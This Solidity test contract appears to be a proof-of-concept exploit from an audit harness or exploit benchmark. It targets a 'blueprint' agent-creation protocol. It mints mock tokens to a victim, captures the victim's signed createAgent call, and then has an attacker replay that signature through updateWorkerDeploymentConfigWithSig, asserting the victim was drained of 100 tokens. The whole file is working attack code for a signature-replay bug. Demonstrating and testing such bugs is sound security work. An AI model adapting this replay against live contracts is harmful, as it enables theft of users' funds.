// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_9016_L05_r1 is ExhibitHarness {
    address private victim;
    address private attacker;
    bytes32 private pid;
    bytes32 private requestID;
    string private proposal;
    string private url;
    bytes private signature;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        victim = vm.addr(0xA11CE);
        attacker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();
        _attack();

        assertEq(mockToken.balanceOf(victim), 900e18, "victim was not drained via sig replay");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        pid = keccak256("replay-project");
        proposal = "base64Proposal";
        url = "app.crestal.network";

        (bytes memory sig, ) = generateSignature(pid, proposal, url);
        signature = sig;

        vm.prank(victim);
        blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0), url, address(mockToken), sig
        );

        requestID = blueprint.getLatestDeploymentRequestID(victim);
    }

    function _attack() private {
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid, requestID);

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, proposal, signature
        );
    }
}
